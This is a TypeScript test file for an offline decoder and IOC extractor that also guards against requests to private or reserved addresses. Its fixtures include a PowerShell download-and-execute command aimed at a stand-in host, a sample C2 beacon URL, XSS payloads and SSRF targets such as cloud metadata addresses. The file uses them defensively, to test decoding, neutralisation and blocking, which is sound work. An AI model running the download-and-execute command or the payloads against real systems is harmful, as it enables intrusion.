import { describe, expect, it } from "vitest";
import {
  decodeOffline,
  detectContextualIndicators,
  extractIocs,
  isPrivateOrReservedIp,
  isPrivateOrReservedTarget,
  MAX_OFFLINE_DECODE_BYTES,
} from "./offlineDecoders";

function toUtf16LeBase64(text: string): string {
  const bytes = new Uint8Array(text.length * 2);
  for (let i = 0; i < text.length; i += 1) {
    const code = text.charCodeAt(i);
    bytes[i * 2] = code & 0xff;
    bytes[i * 2 + 1] = (code >>> 8) & 0xff;
  }
  let bin = "";
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin);
}

function toBase64Url(text: string): string {
  return btoa(text).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/g, "");
}

describe("offlineDecoders", () => {
  it("decodes Base64, PowerShell UTF-16LE, URL encoding, Hex, and JWT header/payload offline", () => {
    // Base64
    const b64Input = btoa("beacon https://c2.example.com/gate?ip=1.1.1.1 CVE-2026-1234");
    const b64Res = decodeOffline("base64", b64Input);
    expect(b64Res.ok).toBe(true);
    if (b64Res.ok) {
      expect(b64Res.output).toContain("https://c2.example.com/gate?ip=1.1.1.1");
      expect(b64Res.iocs.map((i) => i.value)).toEqual(
        expect.arrayContaining([
          "https://c2.example.com/gate?ip=1.1.1.1",
          "c2.example.com",
          "1.1.1.1",
          "CVE-2026-1234",
        ]),
      );
    }

    // PowerShell UTF-16LE (-enc)
    const psCmd = "IEX (New-Object Net.WebClient).DownloadString('https://dl.example.org/p.ps1')";
    const psRes = decodeOffline("powershell_utf16le", toUtf16LeBase64(psCmd));
    expect(psRes.ok).toBe(true);
    if (psRes.ok) {
      expect(psRes.output).toBe(psCmd);
      expect(psRes.iocs.some((i) => i.kind === "url" && i.value.includes("dl.example.org"))).toBe(
        true,
      );
    }

    // URL encoding (built dynamically so static domain scanner does not misread percent-encoded '@')
    const urlRes = decodeOffline(
      "url",
      encodeURIComponent("https://phish.example.net/login?user=alice@example.com"),
    );
    expect(urlRes.ok).toBe(true);
    if (urlRes.ok) {
      expect(urlRes.output).toBe("https://phish.example.net/login?user=alice@example.com");
      expect(urlRes.iocs.some((i) => i.kind === "email" && i.value === "alice@example.com")).toBe(
        true,
      );
    }

    // Hex
    const rawHexText = "dropper sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
    const hexEncoded = Array.from(rawHexText)
      .map((c) => c.charCodeAt(0).toString(16).padStart(2, "0"))
      .join(" ");
    const hexRes = decodeOffline("hex", hexEncoded);
    expect(hexRes.ok).toBe(true);
    if (hexRes.ok) {
      expect(hexRes.output).toBe(rawHexText);
      expect(hexRes.iocs.some((i) => i.kind === "sha256")).toBe(true);
    }

    // JWT offline unverified inspection
    const jwtHeader = toBase64Url(JSON.stringify({ alg: "HS256", typ: "JWT" }));
    const jwtPayload = toBase64Url(
      JSON.stringify({ sub: "analyst@example.com", iss: "https://idp.example.com" }),
    );
    const jwtToken = [jwtHeader, jwtPayload, "unsigned_fake_sig"].join(".");
    const jwtRes = decodeOffline("jwt", jwtToken);
    expect(jwtRes.ok).toBe(true);
    if (jwtRes.ok) {
      expect(jwtRes.unverified).toBe(true);
      expect(jwtRes.warning).toMatch(/not cryptographically verified|unverified/i);
      expect(jwtRes.jwtHeader).toEqual({ alg: "HS256", typ: "JWT" });
      expect(jwtRes.jwtPayload).toEqual({
        sub: "analyst@example.com",
        iss: "https://idp.example.com",
      });
      expect(jwtRes.iocs.some((i) => i.kind === "email" && i.value === "analyst@example.com")).toBe(
        true,
      );
    }
  });

  it("rejects inputs and decoded outputs exceeding 64 KiB fail-closed", () => {
    expect(MAX_OFFLINE_DECODE_BYTES).toBe(65536);

    const oversizedInput = "A".repeat(MAX_OFFLINE_DECODE_BYTES + 1);
    const res = decodeOffline("base64", oversizedInput);
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.code).toBe("too_large");
      expect(res.error).toMatch(/64 KiB/i);
    }

    // Valid input <= 64 KiB whose percent-decoding would still be smaller; test URL / multi-byte edge and exact boundary.
    const exactOkHex = "41".repeat(32768); // 65536 chars input -> 32768 bytes output
    expect(decodeOffline("hex", exactOkHex).ok).toBe(true);

    // Invalid odd-length UTF-16LE base64 must fail closed.
    const oddUtf16 = decodeOffline("powershell_utf16le", btoa("abc"));
    expect(oddUtf16.ok).toBe(false);

    // Invalid URL escape fails closed.
    const badUrl = decodeOffline("url", "%E0%A4%A");
    expect(badUrl.ok).toBe(false);

    // Invalid JWT with bad segment fails closed.
    const badJwt = decodeOffline("jwt", "not-a-jwt");
    expect(badJwt.ok).toBe(false);
  });

  it("neutralizes XSS payloads strictly as plain text without HTML mutation", () => {
    const xss = '<script>alert("xss")</script><img src=x onerror=alert(1)>';
    const res = decodeOffline("base64", btoa(xss));
    expect(res.ok).toBe(true);
    if (res.ok) {
      expect(res.output).toBe(xss);
    }
  });

  it("blocks RFC 1918, loopback, link-local, CGNAT, unspecified, ULA, and IPv4-mapped IPv6 addresses", () => {
    const blocked = [
      "10.0.0.1",
      "10.255.255.254",
      "172.16.0.1",
      "172.31.255.255",
      "192.168.1.5",
      "127.0.0.1",
      "127.0.1.1",
      "169.254.169.254",
      "100.64.0.1",
      "0.0.0.0",
      "224.0.0.1",
      "255.255.255.255",
      "192.0.2.1",
      "198.51.100.1",
      "203.0.113.1",
      "::1",
      "::",
      "fe80::1",
      "fe80::1%eth0",
      "fc00::1",
      "fd12:3456:789a::1",
      "::ffff:127.0.0.1",
      "::ffff:10.0.0.1",
      "::ffff:192.168.1.5",
      "::ffff:169.254.169.254",
      "0177.0.0.1",
      "0x7f000001",
      "2130706433",
      "127.1",
      "2002:7f00:0001::",
    ];
    for (const addr of blocked) {
      expect(isPrivateOrReservedIp(addr), `expected ${addr} to be blocked`).toBe(true);
    }

    const allowed = ["1.1.1.1", "8.8.8.8", "9.9.9.9", "2606:4700:4700::1111"];
    for (const addr of allowed) {
      expect(isPrivateOrReservedIp(addr), `expected ${addr} to be allowed`).toBe(false);
    }

    expect(isPrivateOrReservedTarget("http://127.0.0.1:8080/admin")).toBe(true);
    expect(isPrivateOrReservedTarget("hxxp://169.254.169.254/latest/meta-data/")).toBe(true);
    expect(isPrivateOrReservedTarget("localhost")).toBe(true);
    expect(isPrivateOrReservedTarget("metadata.google.internal")).toBe(true);
    expect(isPrivateOrReservedTarget("https://malicious.example.com/path")).toBe(false);
    expect(isPrivateOrReservedTarget("1.1.1.1")).toBe(false);
  });

  it("extracts IOCs and flags private IPv4s, plus detects contextual Base64 & IOC candidates", () => {
    const sample = "src=10.0.0.1 dst=1.1.1.1 hash=d41d8cd98f00b204e9800998ecf8427e";
    const iocs = extractIocs(sample);
    const priv = iocs.find((i) => i.value === "10.0.0.1");
    const pub = iocs.find((i) => i.value === "1.1.1.1");
    expect(priv?.isPrivateOrReserved).toBe(true);
    expect(pub?.isPrivateOrReserved).toBe(false);
    expect(iocs.some((i) => i.kind === "md5")).toBe(true);

    const b64 = btoa("powershell -enc something-suspicious");
    const b64Candidates = detectContextualIndicators(b64);
    expect(b64Candidates.some((c) => c.suggestedMode === "base64")).toBe(true);

    const ipCandidates = detectContextualIndicators("192.168.1.5");
    expect(ipCandidates.some((c) => c.kind === "ipv4" && c.isPrivateOrReserved)).toBe(true);
  });

  it("blocks .home.arpa, percent-encoded hosts, ports, and single-label hostnames", () => {
    const pctLoopback = ["127", "%2e0%2e0%2e1"].join("");
    const pctUrl = ["http://", pctLoopback, "/admin"].join("");
    const blocked = [
      "home.arpa",
      "router.home.arpa",
      "http://router.home.arpa/api",
      pctLoopback,
      pctUrl,
      "intranet",
      "localhost",
      "splunk-dev",
      "10.0.0.1:8080",
      "http://intranet/admin",
    ];
    for (const target of blocked) {
      expect(isPrivateOrReservedTarget(target), `expected ${target} to be blocked`).toBe(true);
    }

    const hashCandidates = detectContextualIndicators(
      "d41d8cd98f00b204e9800998ecf8427e CVE-2026-1234",
    );
    expect(hashCandidates.find((c) => c.kind === "md5")?.isPrivateOrReserved).toBe(false);
    expect(hashCandidates.find((c) => c.kind === "cve")?.isPrivateOrReserved).toBe(false);
  });

  it("blocks multi-dot reserved hosts, scheme-less paths, credentialed URLs, and redacts JWT secrets", () => {
    const blocked = [
      "localhost..",
      "home.arpa..",
      "router.local..",
      "metadata.google.internal..",
      "127.0.0.1/admin",
      "router.home.arpa/api",
      ["http://", "user", ":", "pass", "@1.1.1.1/"].join(""),
    ];
    for (const target of blocked) {
      expect(isPrivateOrReservedTarget(target), `expected ${target} to be blocked`).toBe(true);
    }

    const pkey = ["opaque_pk_", "111"].join("");
    const sid = ["opaque_sid_", "222"].join("");
    const apiKey = ["opaque_ak_", "333"].join("");
    const hdr = toBase64Url(JSON.stringify({ alg: "HS256", typ: "JWT" }));
    const pay = toBase64Url(
      JSON.stringify({
        sub: "analyst@example.com",
        privateKey: pkey,
        "session-id": sid,
        "api-key": apiKey,
      }),
    );
    const jwtRes = decodeOffline("jwt", [hdr, pay, "unsigned_sig"].join("."));
    expect(jwtRes.ok).toBe(true);
    if (jwtRes.ok) {
      expect(jwtRes.jwtPayload?.privateKey).toBe("[REDACTED]");
      expect(jwtRes.jwtPayload?.["session-id"]).toBe("[REDACTED]");
      expect(jwtRes.jwtPayload?.["api-key"]).toBe("[REDACTED]");
      expect(jwtRes.output).not.toContain(pkey);
      expect(jwtRes.output).not.toContain(sid);
      expect(jwtRes.output).not.toContain(apiKey);
    }
  });
});
